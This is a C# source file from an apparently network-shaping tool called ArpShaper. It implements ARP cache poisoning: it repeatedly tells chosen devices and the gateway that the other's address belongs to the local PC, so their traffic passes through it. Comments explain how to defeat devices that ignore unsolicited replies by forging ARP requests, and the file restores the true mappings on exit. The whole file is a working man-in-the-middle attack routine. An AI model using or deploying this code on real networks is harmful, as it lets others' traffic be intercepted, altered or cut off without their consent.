using System.Net.NetworkInformation;

namespace ArpShaper;

/// <summary>
/// Keeps telling the targets "the gateway is me" and the gateway "the targets are me",
/// so their traffic flows through this PC. Restores the truthful mapping on exit.
/// </summary>
internal sealed class Spoofer : IDisposable
{
    private readonly Lan _lan;
    private readonly PhysicalAddress _gatewayMac;
    private readonly IReadOnlyList<Host> _targets;
    private readonly CancellationTokenSource _cts = new();
    private Task? _loop;
    private int _disposed;

    public Spoofer(Lan lan, PhysicalAddress gatewayMac, IReadOnlyList<Host> targets)
    {
        _lan = lan;
        _gatewayMac = gatewayMac;
        _targets = targets;
    }

    public void Start()
    {
        Poison();
        _loop = Task.Run(async () =>
        {
            using var timer = new PeriodicTimer(TimeSpan.FromSeconds(1));
            try
            {
                while (await timer.WaitForNextTickAsync(_cts.Token)) Poison();
            }
            catch (OperationCanceledException)
            {
                // normal shutdown
            }
        });
    }

    private void Poison() => Announce(truthful: false);

    /// <summary>Send the correct mappings a few times, spaced out, so devices heal immediately.</summary>
    private void Restore()
    {
        for (int i = 0; i < 3; i++)
        {
            Announce(truthful: true);
            if (i < 2) Thread.Sleep(100);
        }
    }

    private void Announce(bool truthful)
    {
        foreach (var t in _targets)
        {
            // target: "192.168.1.1 is at <gatewayMac or myMac>"
            _lan.Send(Lan.BuildArp(
                dstMac: t.Mac,
                senderMac: truthful ? _gatewayMac : _lan.Mac,
                senderIp: _lan.Gateway,
                targetMac: t.Mac,
                targetIp: t.Ip,
                reply: true));

            // gateway: "192.168.1.x is at <targetMac or myMac>"
            _lan.Send(Lan.BuildArp(
                dstMac: _gatewayMac,
                senderMac: truthful ? t.Mac : _lan.Mac,
                senderIp: t.Ip,
                targetMac: _gatewayMac,
                targetIp: _lan.Gateway,
                reply: true));

            if (truthful)
            {
                // Restore with requests as well: devices that ignored our
                // unsolicited replies may also ignore the truthful reply.
                _lan.Send(Lan.BuildArp(
                    dstMac: t.Mac,
                    senderMac: _gatewayMac,
                    senderIp: _lan.Gateway,
                    targetMac: t.Mac,
                    targetIp: t.Ip,
                    reply: false));

                _lan.Send(Lan.BuildArp(
                    dstMac: _gatewayMac,
                    senderMac: t.Mac,
                    senderIp: t.Ip,
                    targetMac: _gatewayMac,
                    targetIp: _lan.Gateway,
                    reply: false));
                continue;
            }

            // Some phones ignore unsolicited ARP replies (Linux arp_accept=0),
            // but still learn the gateway from a request addressed to them.
            // This asks "who has <target>? tell <gateway>" while claiming the
            // gateway's address, which updates the target's gateway cache.
            _lan.Send(Lan.BuildArp(
                dstMac: t.Mac,
                senderMac: _lan.Mac,
                senderIp: _lan.Gateway,
                targetMac: t.Mac,
                targetIp: t.Ip,
                reply: false));

            // Some routers likewise ignore unsolicited replies. A request
            // from the target's address makes the gateway learn our MAC too.
            _lan.Send(Lan.BuildArp(
                dstMac: _gatewayMac,
                senderMac: _lan.Mac,
                senderIp: t.Ip,
                targetMac: _gatewayMac,
                targetIp: _lan.Gateway,
                reply: false));
        }
    }

    public void Dispose()
    {
        if (Interlocked.Exchange(ref _disposed, 1) != 0) return;

        _cts.Cancel();
        try { _loop?.Wait(TimeSpan.FromSeconds(1)); } catch { /* timer raced */ }
        Restore();
        _cts.Dispose();
    }
}
